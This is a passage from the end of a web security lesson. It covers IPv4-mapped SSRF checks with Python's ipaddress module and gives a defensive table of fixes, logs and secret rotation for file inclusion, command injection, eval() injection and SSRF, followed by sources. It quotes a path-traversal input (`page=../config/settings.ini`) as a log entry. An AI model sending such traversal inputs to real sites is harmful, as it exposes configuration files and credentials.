3. The real run printed `loopback=False` and `mapped=127.0.0.1` for `::ffff:127.0.0.1`, and `global=True` only for `8.8.8.8`. **`is_global`, after unwrapping.** It refuses loopback, private, link-local and unspecified addresses without your listing them. It isn't complete: multicast addresses and `64:ff9b::/96` are global to Python too, so the fixed check handles those itself. The run shows why to test the pieces: a property's name (`is_loopback`) promised more than it checked for one form.
4. **A model table.**

    - LFI of the settings file: fix, page names from a list; net, `open_basedir`; seen in the PHP server log (`page=../config/settings.ini`) and blocked by the firewall (930110); replace `export_token`, and the database password too, because the same flaw showed it through `php://filter`.
    - Included upload: fix, page names from a list, and uploads stored outside anything that includes or runs files ([Uploads, traversal and deserialization](21-06_file-handling-flaws.md) (Lesson 21.6)); net, none caught it here; seen only in the server log as an ordinary-looking `page=uploads/note.txt`; replace every secret the web server's account can read, because the note ran as code.
    - RFI: fix, page list; net, `allow_url_include` off; seen as three warnings in the log and, when it worked, a request in the attacker's listener log; replace the same secrets as for the upload if it worked, and none for the three failed includes.
    - Blind command injection: fix, no shell, arguments as a list, IP address validation; net, the service running as a low-privilege account and alerts when it starts a shell; seen in the app's log (the whole payload), in response time, and in the listener's log; replace every secret the service's account can read.
    - `eval()` code injection: fix, a parser that allows only arithmetic; net, low privilege; seen in the app's log, and blocked by the firewall only through a PHP rule; replace every secret the service's account can read.
    - IPv4-mapped SSRF: fix, resolve once, unwrap, allow only public addresses, connect to the checked address; net, network segmentation so the import service can't reach internal services; seen in the import service's own log, `loopback-fetch.log`, with the URL and the decision `imported`. The firewall's audit log shows the request too, but only as an ordinary one with status 200. Replace the internal service's token.

## Sources and further reading

Sources and facts checked as of December 3, 2026. What the lesson says about multicast, reserved and site-local addresses and `64:ff9b::/96` was added and run on January 1, 2027.

- NIST National Vulnerability Database, [CVE-2024-4577](https://nvd.nist.gov/vuln/detail/CVE-2024-4577), read through the NVD API on December 3, 2026: the description (PHP-CGI on Windows, "Best-Fit" character replacement, options passed to the PHP binary, source disclosure and arbitrary PHP code), published June 9, 2024, CWE-78, scored 9.8 by the PHP project and NVD, fixed in 8.1.29, 8.2.20 and 8.3.8.
- CISA, [Known Exploited Vulnerabilities Catalog](https://www.cisa.gov/known-exploited-vulnerabilities-catalog), catalog version 2026.12.03: CVE-2024-4577 added June 12, 2024, known ransomware campaign use.
- Ubuntu, [CVE-2024-4577](https://ubuntu.com/security/CVE-2024-4577) (accessed December 3, 2026): php8.3 on Ubuntu 24.04 LTS not affected, "a Windows specific issue".
- PHP Manual, [include](https://www.php.net/manual/en/function.include.php) (included files are parsed as PHP, warnings on failure, URL include wrappers), [Filesystem and Streams configuration options](https://www.php.net/manual/en/filesystem.configuration.php) (`allow_url_include` default 0 and deprecated as of PHP 7.4.0; `allow_url_fopen` default 1) and [Description of core php.ini directives](https://www.php.net/manual/en/ini.core.php) (`open_basedir` and its caution).
- MITRE CWE, [CWE-98: Improper Control of Filename for Include/Require Statement in PHP Program](https://cwe.mitre.org/data/definitions/98.html) (RFI and LFI, files holding injected code, `allow_url_include` stops RFI but not LFI) and [CWE-94: Improper Control of Generation of Code](https://cwe.mitre.org/data/definitions/94.html) (the Python `eval()` example).
- Python documentation, [subprocess](https://docs.python.org/3/library/subprocess.html) (security considerations, `shell=True`, a sequence of arguments preferred), [ast](https://docs.python.org/3/library/ast.html) (`parse` with `mode="eval"`, `literal_eval` and its warning) and [ipaddress](https://docs.python.org/3/library/ipaddress.html) (`is_global` and `is_private` follow the embedded address for IPv4-mapped addresses; `ipv4_mapped`).
- RFC 6052, [IPv6 Addressing of IPv4/IPv6 Translators](https://www.rfc-editor.org/rfc/rfc6052.txt), read on January 1, 2027: the well-known prefix `64:ff9b::/96` (section 2.1), no non-global IPv4 addresses in it and translators dropping such packets (section 3.1), and network-specific prefixes.
- OWASP, [A05:2025 Injection](https://top10.owasp.org/2025/A05_2025-Injection/): OS command injection and CWE-78, 94 and 98 among its mapped weaknesses.
- Files of the Ubuntu 24.04 packages `modsecurity-crs` 3.3.5-2 and `libapache2-mod-security2` 2.9.7-1build3, and PHP 8.3.6 (`php8.3-cli` 8.3.6-0ubuntu0.24.04.14), run on December 3, 2026: the rule IDs and messages in the firewall example, and the PHP warnings shown.

---

Previous: [Template, XML and object injection](21-10_template-and-xml-injection.md) (Lesson 21.10)

[Module 21 overview](00_Module_overview.md)

Next: [SQL injection in depth](21-12_sql-injection-in-depth.md) (Lesson 21.12)
